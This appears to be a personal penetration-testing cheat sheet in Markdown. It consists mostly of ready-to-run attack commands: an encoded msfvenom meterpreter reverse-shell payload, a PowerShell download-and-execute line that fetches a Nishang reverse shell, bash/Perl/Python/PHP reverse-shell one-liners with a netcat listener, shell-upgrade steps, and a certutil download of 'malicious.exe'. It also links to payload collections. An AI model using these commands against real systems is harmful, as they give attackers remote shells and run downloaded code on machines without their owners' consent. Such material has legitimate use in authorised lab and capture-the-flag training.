# msfvenom
     msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST=10.9.4.234 LPORT=4444 -f exe -o bad.exe   

# whoami 
     whoami /priv

# next powershelgl
     powershell iex (New-Object Net.WebClient).DownloadString('http://10.9.4.234/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress 10.9.4.234 -Port 4444 

## power shell
https://github.com/samratashok/nishang/


# Linux exploit suggester
[linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)

https://github.com/mzet-/linux-exploit-suggester

# Reverse shell
[PenTestMonkey Reverse Shell](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md#powershell
https://revshells.com

## Bash
### Method 1
     bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
### Method 2
     rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f

## Perl
     perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

## Python
     python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

## PHP
     php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

     nc -lvnp 1234
#### c2 command
     python -c "import pty;pty.spawn('/bin/bash')"

     Ctrl-Z
     stty raw -echo; fg
     enter
     enter

## SSH tunnel
ssh -L local_port:target_ip:target_port id@ip

      ssh -L 9000:10.10.10.1:80  root@10.10.10.10.10

# certutil
      certutil.exe -urlcache -split -f "https://hackers.home/malicious.exe" bad.exe

# more
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md